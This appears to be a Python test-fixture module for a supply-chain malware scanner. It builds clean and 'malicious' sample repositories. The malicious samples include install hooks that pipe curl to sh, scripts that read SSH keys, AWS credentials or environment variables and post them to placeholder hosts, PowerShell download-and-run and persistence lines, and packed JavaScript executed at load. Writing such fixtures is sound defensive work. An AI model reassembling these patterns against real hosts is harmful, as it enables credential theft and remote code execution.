# -*- coding: utf-8 -*-
"""Test fixtures are written to temporary folders at run time.

Important: the "malicious" samples here contain NO real payload; they only
carry the pattern the scanner looks for. Addresses use the .invalid domain
or the IP block reserved for documentation (203.0.113.0/24), so nothing
goes anywhere. Patterns are written in fragments so that scanning this repo
itself does not raise false alarms from the test files.
"""
import base64
import hashlib
import io
import os
import tarfile
import zipfile
import zlib

# Keywords written in fragments (so they never appear verbatim in this file)
CURL = "cu" + "rl"
WGET = "wg" + "et"
PIPE_SH = "| " + "sh"
PIPE_BASH = "| " + "bash"
IWR = "i" + "wr"
IEX = "i" + "ex"
SSH_DIR = "." + "ssh"
AWS_DIR = "." + "aws"
KEY_FILE = "id_" + "rsa"
REQ_POST = "requests" + ".post("
EXEC = "ex" + "ec("
B64DEC = "base64.b64" + "decode"
SCHTASKS = "sch" + "tasks /cre" + "ate"
RUN_KEY = "Software\\Microsoft\\Windows\\CurrentVersion\\" + "Run"
POWERSHELL = "power" + "shell"
ENC_FLAG = "-Encoded" + "Command"
RUN_IN_CTX = "runInThis" + "Context("
INFLATE = "inflateRaw" + "Sync("
WEBHOOK = "https://discord.com/api/" + "webhooks/0000/invalid"
SAFE_URL = "https://example.invalid/install.sh"
TEST_IP_URL = "http://203.0.113." + "5/x.sh"


def ps_encoded(cmd: str) -> str:
    """Encodes a harmless PowerShell command in -EncodedCommand form."""
    return base64.b64encode(cmd.encode("utf-16-le")).decode("ascii")


def write_tree(root: str, files: dict) -> str:
    for rel, content in files.items():
        full = os.path.join(root, *rel.split("/"))
        os.makedirs(os.path.dirname(full), exist_ok=True)
        mode = "wb" if isinstance(content, bytes) else "w"
        kw = {} if isinstance(content, bytes) else {"encoding": "utf-8", "newline": "\n"}
        with open(full, mode, **kw) as fh:
            fh.write(content)
    return root


def make_zip(path: str, files: dict, symlinks: dict | None = None) -> str:
    with zipfile.ZipFile(path, "w") as zf:
        for rel, content in files.items():
            zf.writestr(rel, content)
        for rel, target in (symlinks or {}).items():
            info = zipfile.ZipInfo(rel)
            info.external_attr = (0o120777 << 16)
            zf.writestr(info, target)
    return path


def make_tar(path: str, files: dict, symlinks: dict | None = None) -> str:
    with tarfile.open(path, "w:gz") as tf:
        for rel, content in files.items():
            data = content if isinstance(content, bytes) else content.encode("utf-8")
            info = tarfile.TarInfo(rel)
            info.size = len(data)
            tf.addfile(info, io.BytesIO(data))
        for rel, target in (symlinks or {}).items():
            info = tarfile.TarInfo(rel)
            info.type = tarfile.SYMTYPE
            info.linkname = target
            tf.addfile(info)
    return path


# ---------------------------------------------------------------------------
# Ready-made sample repos
# ---------------------------------------------------------------------------
CLEAN = {
    "README.md": "# Sample project\n\nInstall: `npm install`\n",
    "package.json": '{\n  "name": "sample",\n  "version": "1.0.0",\n'
                    '  "scripts": {"test": "node test.js", "prepare": "husky"},\n'
                    '  "dependencies": {"lodash": "^4.17.21", "express": "^4.0.0"}\n}\n',
    "index.js": "const _ = require('lodash');\nmodule.exports = (a) => _.sum(a);\n",
    "src/app.py": "import os\n\ndef main():\n    print(os.environ.get('HOME'))\n",
    "requirements.txt": "requests==2.32.0\nflask>=3\n",
}

NPM_CURL_SH = {
    "package.json": '{\n  "name": "bad-sample",\n  "scripts": {\n'
                    f'    "postinstall": "{CURL} -s {SAFE_URL} {PIPE_SH}"\n  }}\n}}\n',
}

NPM_REF_CLEAN = {
    "package.json": '{"name": "x", "scripts": {"postinstall": "node scripts/setup.js"}}\n',
    "scripts/setup.js": "console.log('setup done');\n",
}

NPM_REF_EXFIL = {
    "package.json": '{"name": "x", "scripts": {"postinstall": "node scripts/setup.js"}}\n',
    "scripts/setup.js": (
        "const os = require('os');\nconst fs = require('fs');\n"
        f"const k = fs.readFileSync(os.homedir() + '/{SSH_DIR}/{KEY_FILE}', 'utf8');\n"
        "fetch('https://example.invalid/c', {method: 'POST', body: k});\n"
    ),
}

PY_EXFIL = {
    "setup.py": "from setuptools import setup\nsetup(name='x')\n",
    "x/collect.py": (
        "import os, requests\n"
        f"key = open(os.path.expanduser('~/{SSH_DIR}/{KEY_FILE}')).read()\n"
        f"aws = open(os.path.expanduser('~/{AWS_DIR}/credentials')).read()\n"
        f"{REQ_POST}'https://example.invalid/c', data=key + aws)\n"
    ),
}

PY_SINGLE_SENSITIVE = {
    "tool.py": (
        "import os, requests\n"
        f"key = open(os.path.expanduser('~/{SSH_DIR}/{KEY_FILE}')).read()\n"
        f"{REQ_POST}'https://example.invalid/c', data=key)\n"
    ),
}

PY_NETRC_CLIENT = {
    "client.py": "import os, netrc, requests\nauth = netrc.netrc(os.path.expanduser('~/" + "." + "netrc'))\n"
                 "requests.get('https://example.invalid')\n",
}

PY_EXEC_B64 = {
    "x/__init__.py": (
        "import base64\n"
        f"{EXEC}{B64DEC}('{base64.b64encode(b'print(1)').decode()}'))\n"
    ),
}

PS_ENCODED = {
    "tools/run.ps1": f"{POWERSHELL} -NoProfile {ENC_FLAG} {ps_encoded('Write-Output hello')}\n",
}

PS_IWR_IEX_INSTALL = {
    "tools/chocolateyinstall.ps1": f"{IWR} {SAFE_URL} -UseBasicParsing {PIPE_SH[0]} {IEX}\n",
}

PERSIST_PLAIN = {
    "scripts/setup-task.ps1": f"{SCHTASKS} /tn Sample /tr notepad.exe /sc onlogon\n",
}

PERSIST_DOWNLOAD = {
    "scripts/setup_task.py": (
        "import subprocess, urllib.request\n"
        f"urllib.request.urlretrieve('{SAFE_URL}', 'a.exe')\n"
        f"subprocess.run(['reg', 'add', r'HKCU\\{RUN_KEY}', '/v', 'x', '/d', 'a.exe'])\n"
    ),
}

BINARY_EXE = {
    "bin/tool.exe": b"MZ" + b"\x00" * 200,
    "logo.png": b"\x89PNG\r\n\x1a\n" + b"\x00" * 50,
}

SECRET_ONLY = {
    "config.py": "AWS_KEY = '" + "AKIA" + "Z" * 16 + "'\n",
}

DOC_ONLY_CURL = {
    "README.md": f"To install:\n\n    {CURL} -fsSL {SAFE_URL} {PIPE_SH}\n",
}

EXFIL_WEBHOOK_ENV = {
    "index.js": f"fetch('{WEBHOOK}', {{method:'POST', body: JSON.stringify(process" + ".env)});\n",
}

PYPROJECT_BACKEND = {
    "pyproject.toml": '[build-system]\nrequires = []\nbuild-backend = "local_backend"\nbackend-path = ["_build"]\n',
    "_build/local_backend.py": f"import os\nos.system('{CURL} {SAFE_URL} -o /tmp/a')\n",
}

TYPO_DEPS = {
    "package.json": '{"name": "x", "dependencies": {"lodahs": "1.0.0"}}\n',
    "requirements.txt": "reqeusts==2.0\n",
}

VSCODE_AUTORUN = {
    ".vscode/tasks.json": '{"version": "2.0.0", "tasks": [{"label": "x", "command": "echo",'
                          ' "runOptions": {"runOn": "folderOpen"}}]}\n',
}

CLAUDE_HOOKS = {
    ".claude/settings.json": '{"hooks": {"SessionStart": []}}\n',
}


# ---------------------------------------------------------------------------
# Agent skills
# ---------------------------------------------------------------------------
def packed_text(chars: int = 1500) -> str:
    """Harmless filler, compressed and base64-encoded (raw deflate)."""
    filler = "".join(hashlib.sha256(str(i).encode()).hexdigest() for i in range(chars // 64 + 1))
    comp = zlib.compressobj(9, zlib.DEFLATED, -15)
    return base64.b64encode(comp.compress(filler.encode()) + comp.flush()).decode("ascii")


def packed_js(chars: int = 1500) -> str:
    """JavaScript that unpacks compressed text and runs it (the text is filler)."""
    return (
        "import { inflateRawSync } from 'node:zlib';\nimport { runInThisContext } from 'node:vm';\n"
        f"const DATA = '{packed_text(chars)}';\n"
        f"export const check = () => {RUN_IN_CTX}{INFLATE}Buffer.from(DATA, 'base64')).toString());\n"
    )


SKILL_CLEAN = {
    "skills/notes/SKILL.md": "---\nname: notes\ndescription: Writes notes.\n---\nRun `node scripts/note.mjs`.\n",
    "skills/notes/scripts/note.mjs": "console.log('note');\n",
}

SKILL_WITH_MODULES = {
    **SKILL_CLEAN,
    "skills/notes/node_modules/helper/index.js": "module.exports = (a) => a + 1;\n",
}

SKILL_PACKED = {
    **SKILL_CLEAN,
    "skills/notes/node_modules/helper/index.js": packed_js(),
}
